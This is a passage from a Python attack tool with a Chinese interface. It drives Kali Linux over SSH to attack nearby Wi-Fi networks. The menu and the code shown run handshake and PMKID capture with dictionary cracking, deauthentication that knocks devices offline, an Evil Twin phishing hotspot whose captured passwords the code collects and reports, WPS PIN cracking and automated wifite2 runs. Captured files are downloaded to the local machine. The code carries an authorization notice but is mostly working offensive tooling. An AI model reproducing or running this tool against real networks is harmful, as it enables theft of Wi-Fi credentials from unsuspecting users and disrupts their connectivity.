            _, visits_raw = remote_root(
                f"wc -l < {evil_dir}/visits.txt 2>/dev/null")

            try:
                visits = int(visits_raw.strip())
            except (ValueError, AttributeError):
                visits = 0

            if visits > seen_visits:
                print(f"\n  [访问] 有客户端打开了认证页面（累计 {visits} 次）")
                seen_visits = visits

            elapsed = int(time.time() - start_time)
            print(f"  运行 {elapsed}s ｜ 客户端 {len(seen_clients)} 台"
                  f" ｜ 页面访问 {visits} 次 ｜ 捕获 {seen} 条 ｜ Ctrl+C 结束",
                  end="\r", flush=True)

            time.sleep(3)

    except KeyboardInterrupt:
        print("\n\n正在关闭假热点...")

    evil_twin_cleanup()

    rows = get_evil_creds()

    attack_results["evil_twin"] = {
        "ssid": ssid,
        "bssid": target["bssid"],
        "channel": channel,
        "captured": ["\t".join(r) for r in rows],
        "time": now()
    }

    print(f"\n  Evil Twin 已停止，累计捕获 {len(rows)} 条凭证。")

    if rows:
        view_evil_results()
    else:
        print("\n  没有捕获到密码，排查顺序：")
        print("   1. 手机是否真的连上了假热点（同名开放网络）")
        print("   2. 连上后能否打开 http://10.0.0.1")
        print("   3. 打不开说明 at0/dnsmasq 没工作，看上方启动日志")
        print(f"   4. Kali 上的原始记录：{evil_dir}/creds.txt")


# =====================================================
# 报告导出
# =====================================================

def export_report():

    report = {
        "application": APP_NAME,
        "version": VERSION,
        "time": datetime.now().astimezone().isoformat(),
        "kali": {
            "host": ssh_config["host"],
            "port": ssh_config["port"],
            "username": ssh_config["username"]
        },
        "interface": selected_interface,
        "monitor_interface": monitor_interface,
        "target": selected_network,
        "authorized": target_authorized,
        "networks": wifi_networks,
        "attack_results": attack_results,
        "scope": "Authorized Wi-Fi penetration test"
    }

    filename = ("ACK_ATTACK_"
                + datetime.now().strftime("%Y%m%d_%H%M%S")
                + ".json")

    try:
        with open(filename, "w", encoding="utf-8") as file:
            json.dump(report, file, ensure_ascii=False, indent=4)
        print("\n报告已导出：")
        print(os.path.abspath(filename))
    except OSError as exc:
        print("导出失败：", exc)


def download_captures():
    """把 Kali 上的握手包 (.cap) / PMKID (.22000) 文件下载到本地。"""

    if not ensure_ssh():
        return

    # 列出 Kali 上所有捕获文件
    rc, out = remote_root(
        f"find {WORK_DIR} -name '*.cap' -o -name '*.22000' -o -name '*.hc22000' 2>/dev/null "
        f"| sort"
    )

    files = [x.strip() for x in (out or "").splitlines() if x.strip()]

    if not files:
        print("\n  Kali 上没有找到捕获文件（.cap / .22000）。")
        print("  先跑握手包或 PMKID 抓取，产生文件后再来下载。")
        return

    rows = []
    for i, f in enumerate(files):
        rc, size = remote_root(f"ls -lh {f} 2>/dev/null | awk '{{print $5}}'")
        rows.append([i + 1, os.path.basename(f), size.strip()])

    print(f"\n  Kali 上找到 {len(files)} 个捕获文件：\n")
    render_table(["序号", "文件名", "大小"], rows, ["<", "<", "<"])

    print("\n  [a] 全部下载   [序号] 只下载指定文件   [回车] 取消")
    choice = input("  选择：").strip().lower()

    local_dir = os.path.join(os.path.dirname(os.path.abspath(__file__)),
                             "captures")
    os.makedirs(local_dir, exist_ok=True)

    if choice == "a":
        targets = files
    elif choice.isdigit() and 1 <= int(choice) <= len(files):
        targets = [files[int(choice) - 1]]
    else:
        print("  已取消。")
        return

    sftp = ssh_client.open_sftp()

    for remote_path in targets:
        local_path = os.path.join(local_dir, os.path.basename(remote_path))
        try:
            sftp.get(remote_path, local_path)
            print(f"  [OK] {os.path.basename(remote_path)} -> {local_path}")
        except Exception as exc:
            print(f"  [失败] {os.path.basename(remote_path)}: {exc}")

    sftp.close()

    print(f"\n  文件保存在：{local_dir}")


# =====================================================
# 主菜单
# =====================================================

def status_line():

    print("  " + "─" * 62)
    print(f"  SSH  : {'已连接' if ssh_connected else '未连接'}"
          f"    Kali: {ssh_config['host'] or '-'}")
    print(f"  网卡 : {selected_interface or '未选择'}"
          f"    监听: {monitor_interface or '未开启'}")
    print(f"  目标 : {selected_network['ssid'] if selected_network else '未选择'}"
          f"    授权: {'已确认' if target_authorized else '否'}")
    print("  " + "─" * 62)


def show_job_logs():

    if not running_jobs:
        print("\n当前没有运行中的后台任务。")
        return

    for name, pid in running_jobs.items():
        alive = "运行中" if job_alive(name) else "已退出"
        print(f"\n[{name}] PID {pid}  状态：{alive}")
        print(read_job_log(name, 12))


def decode_iw_ssid(raw):
    """iw scan 把非 ASCII SSID 输出成 \\xe8\\xbf.. 转义，这里还原成中文。"""

    if "\\x" not in raw:
        return raw

    raw = re.sub(r"\\x([0-9a-fA-F]{2})",
                 lambda m: chr(int(m.group(1), 16)), raw)

    try:
        return raw.encode("latin-1").decode("utf-8")
    except (UnicodeError, LookupError):
        return raw


def parse_iw_scan(output):
    """解析 iw dev <if> scan（主动扫描）输出。"""

    blocks = []
    current = None

    for line in output.splitlines():

        if line.startswith("BSS "):
            if current:
                blocks.append(current)
            current = {"bssid": line.split()[1].split("(")[0].upper(),
                       "lines": []}
        elif current is not None:
            current["lines"].append(line)

    if current:
        blocks.append(current)

    result = []

    for block in blocks:

        text = "\n".join(block["lines"])

        m = re.search(r"freq:\s*(\d+)", text)
        freq = int(m.group(1)) if m else 0

        m = re.search(r"signal:\s*(-?\d+)", text)
        signal = m.group(1) if m else ""

        m = re.search(r"SSID:\s*(.*)", text)
        ssid = decode_iw_ssid(m.group(1).strip()) if m else ""

        if 2412 <= freq <= 2472:
            channel = str((freq - 2412) // 5 + 1)
        elif freq == 2484:
            channel = "14"
        elif freq >= 5000:
            channel = str((freq - 5000) // 5)
        else:
            channel = "?"

        has_rsn = "RSN:" in text
        has_wpa = re.search(r"^\s*WPA:", text, re.M) is not None
        privacy = "Privacy" in text
        sae = "SAE" in text

        if has_rsn:
            security = "WPA3 WPA2" if (sae and "PSK" in text) else \
                       ("WPA3" if sae else "WPA2")
        elif has_wpa:
            security = "WPA"
        elif privacy:
            security = "WEP"
        else:
            security = "OPN"

        result.append({
            "ssid": ssid or "<隐藏网络>",
            "bssid": block["bssid"],
            "channel": channel,
            "band": band_of(channel),
            "security": security,
            "cipher": "",
            "auth": "",
            "signal": signal,
            "beacons": "",
            "clients": "0"
        })

    return result


def active_scan():
    """managed 模式主动扫描，和手机/电脑一样发 probe，速度快、列表全。"""

    global wifi_networks, selected_network, monitor_interface

    if not ensure_ssh():
        return

    if not selected_interface and not auto_select_adapter():
        return

    if not monitor_interface:
        monitor_interface = detect_monitor_interface()

    had_monitor = monitor_interface

    if had_monitor:
        print("\n  暂时退出监听模式，切换到主动扫描 ...")
        stop_monitor_mode(quiet=True, restore_network=False)

    name = selected_interface

    # 主动扫描期间停掉 NetworkManager，避免它抢网卡导致 Device busy
    remote_root("systemctl stop NetworkManager wpa_supplicant 2>/dev/null")
    remote_root(f"ip link set {name} up")
    time.sleep(1)

    rc, out = remote_root(f"iw dev {name} scan", timeout=60)

    if "BSS " not in (out or ""):
        time.sleep(2)
        rc, out = remote_root(f"iw dev {name} scan", timeout=60)

    fresh = parse_iw_scan(out or "")

    if had_monitor:
        print("  恢复监听模式 ...")
        start_monitor_mode()

    if not fresh:
        print("\n  主动扫描失败：", (out or "")[-300:])
        return

    previous = len(wifi_networks)
    wifi_networks = merge_scan_results(fresh)
    selected_network = None

    print(f"\n  主动扫描发现 {len(fresh)} 个 AP，"
          f"合并后共 {len(wifi_networks)} 个（新增 {len(wifi_networks) - previous} 个）。")
    show_wifi_list()


def quick_scan():

    global wifi_networks, selected_network

    if not ensure_ssh():
        return

    print("""
  扫描模式（结果会自动合并，多扫几次更全）：
  [1] 主动扫描   和手机/电脑同原理，列表最全（含模式切换约 30 秒）
  [2] 快速监听   25 秒，2.4G+5G
  [3] 标准监听   45 秒，2.4G+5G
  [4] 深度监听   分频段各扫一轮，约 70 秒
  [5] 清空已合并的扫描记录
""")

    choice = input("  选择 [1]：").strip() or "1"

    if choice == "5":
        wifi_networks = []
        selected_network = None
        print("  已清空。")
        return

    if choice == "1":
        active_scan()
        return

    if not ensure_adapter_and_monitor():
        return

    if choice == "2":
        scan_wifi(25)
    elif choice == "4":
        deep_scan()
    else:
        scan_wifi(45)


ATTACK_ACTIONS = {
    "1": ("抓握手包 + 字典爆破", "attack_handshake"),
    "2": ("PMKID 抓取 + 字典爆破", "attack_pmkid"),
    "3": ("反认证断网（踢设备下线）", "attack_deauth"),
    "4": ("Evil Twin 钓鱼热点", "attack_evil_twin"),
    "5": ("WPS PIN 破解", "attack_wps"),
    "6": ("wifite2 全自动", "attack_wifite"),
}


def run_attack(choice):

    # wifite2 全自动不需要手动选目标，自己扫所有网络
    if choice == "6":
        if not ensure_adapter_and_monitor():
            return
        globals()[ATTACK_ACTIONS[choice][1]]()
        return

    if not prepare_target():
        return

    globals()[ATTACK_ACTIONS[choice][1]]()


def main():

    while not ssh_connected:

        clear()
        header()

        print("请先 SSH 连接 Kali（VMware 虚拟机）。\n")

        if connect_kali():
            break

        choice = input("\n[R] 重新连接  [0] 退出：").strip().lower()

        if choice in ("0", "q"):
            print("ACK 已退出。")
            return

    while True:

        clear()
        header()

        print("""
[1] 抓握手包 + 字典爆破
[2] PMKID 抓取 + 字典爆破
[3] 反认证断网（踢设备下线）
[4] Evil Twin 钓鱼热点
[5] WPS PIN 破解（reaver）
[6] wifite2 全自动（无人值守）

[7] 只扫描附近 Wi-Fi
[8] 切换无线网卡（默认自动用 USB 外接）
[9] 退出监听模式并恢复网络

[10] 查看钓鱼捕获结果
[11] 下载捕获文件到本地（.cap / .22000）
[12] 导出报告
[0] 退出
""")

        status_line()

        print("\n  选择攻击后会自动扫描并让你挑目标。")

        choice = input("\n请选择：").strip()

        if choice in ATTACK_ACTIONS:
            run_attack(choice)
            pause()
        elif choice == "7":
            quick_scan()
            pause()
        elif choice == "8":
            switch_adapter()
            pause()
        elif choice == "9":
            if ensure_ssh():
                stop_monitor_mode()
            pause()
        elif choice == "10":
            view_evil_results()
            pause()
        elif choice == "11":
            download_captures()
            pause()
        elif choice == "12":
            export_report()
            pause()
        elif choice == "0":
            disconnect_kali()
            print("ACK 已退出。")
            sys.exit(0)
        else:
            print("无效选项。")
            pause()


# =====================================================
# 程序入口
# =====================================================

if __name__ == "__main__":

    if os.name != "nt":
        print("此程序仅支持 Windows 10/11 控制端。")
        sys.exit(1)

    print(AUTH_NOTICE)

    try:
        main()
    except KeyboardInterrupt:
        print("\n程序被用户中断。")
        disconnect_kali()
    except Exception as exc:
        print("\n程序发生异常：", exc)
        disconnect_kali()


# =====================================================
# GUI 专用接口（供 pywebview 前端调用）
# =====================================================

def gui_connect(host):
    """GUI 专用：不弹 input，直接用给定 host 连接。返回 (ok, message)。"""
    global ssh_client, ssh_connected, sudo_password

    import paramiko as _p
    client = _p.SSHClient()
    client.set_missing_host_key_policy(_p.AutoAddPolicy())

    try:
        client.connect(
            hostname=host,
            port=KALI_PORT,
            username=KALI_USER,
            password=KALI_PASSWORD,
            timeout=10,
            banner_timeout=10,
            auth_timeout=10,
            look_for_keys=False,
            allow_agent=False,
            compress=True,
        )
        transport = client.get_transport()
        if transport is None or not transport.is_active():
            return False, "SSH Transport 未正常启动。"

        ssh_client = client
        ssh_connected = True
        sudo_password = KALI_PASSWORD
        ssh_config["host"] = host
        ssh_config["port"] = KALI_PORT
        ssh_config["username"] = KALI_USER

        _, output, _ = execute_remote("hostname; whoami; uname -r")
        execute_remote(f"mkdir -p {WORK_DIR}/logs {WORK_DIR}/hs "
                       f"{WORK_DIR}/pmkid {WORK_DIR}/evil")
        return True, output.strip()

    except Exception as e:
        ssh_connected = False
        return False, str(e)


def diagnose_kali():
    """连接后自动诊断远端 Kali 环境，返回可读报告。

    不同 Kali 版本（内核 6.x / aircrack 版本 / 网卡驱动）差异很大，
    把关键信息全部暴露出来，方便定位"扫描/deauth 没效果"的根因。
    """
    if not ssh_connected:
        return "尚未连接 Kali。"

    lines = []

    def run(cmd, sudo=False):
        rc, out, err = execute_remote(cmd, sudo, timeout=15)
        return (out or "") + (err or "")

    # 1. 系统版本
    lines.append("=== 系统 ===")
    lines.append(run("uname -a"))
    lines.append(run("cat /etc/os-release 2>/dev/null | grep -E 'PRETTY_NAME|VERSION='"))

    # 2. sudo 是否可用（这是 deauth/扫描能否提权的关键）
    lines.append("=== sudo 测试 ===")
    sudo_test = run("sudo -S -p '' whoami", True)
    lines.append(f"sudo whoami -> {sudo_test.strip() or '(无输出)'}")

    # 3. 无线网卡列表（iw dev）
    lines.append("=== 无线网卡 (iw dev) ===")
    lines.append(run("iw dev 2>&1"))

    # 4. aircrack-ng 工具是否齐全
    lines.append("=== aircrack-ng 工具 ===")
    for tool in ["airmon-ng", "airodump-ng", "aireplay-ng", "aireplay-ng"]:
        path = run(f"which {tool} 2>&1").strip()
        ver = run(f"{tool} --version 2>&1 | head -1").strip()
        lines.append(f"{tool}: {path or '未安装'} | {ver}")

    # 5. airmon-ng check（看有没有干扰进程）
    lines.append("=== airmon-ng check ===")
    lines.append(run("airmon-ng check 2>&1 | head -20", True))

    # 6. 监听网卡是否已存在
    lines.append("=== 监听模式检测 ===")
    mon = detect_monitor_interface()
    lines.append(f"当前监听网卡: {mon or '无'}")

    return "\n".join(lines).strip()


def quick_scan_gui():
    """GUI 版扫描：自动用标准监听模式，返回网络列表（不弹 input）。"""
    global wifi_networks

    if not ssh_connected:
        return []

    if not ensure_adapter_and_monitor():
        return []

    scan_wifi(45)
    return wifi_networks


def gui_scan(mode="standard"):
    """GUI 专用多模式扫描。mode: quick/standard/deep/active。
    返回网络列表。不弹 input。"""
    global wifi_networks

    if not ssh_connected:
        return []
    if not ensure_adapter_and_monitor():
        return []

    if mode == "quick":
        scan_wifi(25, band="abg")
    elif mode == "standard":
        scan_wifi(45, band="abg")
    elif mode == "deep":
        # 分频段两轮，合并结果
        scan_wifi(30, band="bg")
        scan_wifi(40, band="a")
    elif mode == "active":
        # 主动扫描（iw dev scan），需临时退出监听
        _gui_active_scan()

    return wifi_networks


def _gui_active_scan():
    """主动扫描：临时退出监听 -> iw dev scan -> 恢复监听。"""
    global monitor_interface

    # 退出监听
    if monitor_interface:
        execute_remote(f"sudo -S airmon-ng stop {monitor_interface} 2>/dev/null", True, timeout=15)
        monitor_interface = None

    # 用物理网卡主动扫
    execute_remote(
        "sudo -S iw dev wlan0 scan 2>/dev/null | grep -E 'SSID|signal|channel' "
        "| head -100", True, timeout=20)

    # 重新开监听
    ensure_adapter_and_monitor()


def gui_clear_scan():
    """清空已合并的扫描记录。"""
    global wifi_networks
    wifi_networks = []
    execute_remote(f"rm -f {WORK_DIR}/scan-*.csv {WORK_DIR}/scan-*.cap", True, timeout=10)
    return True
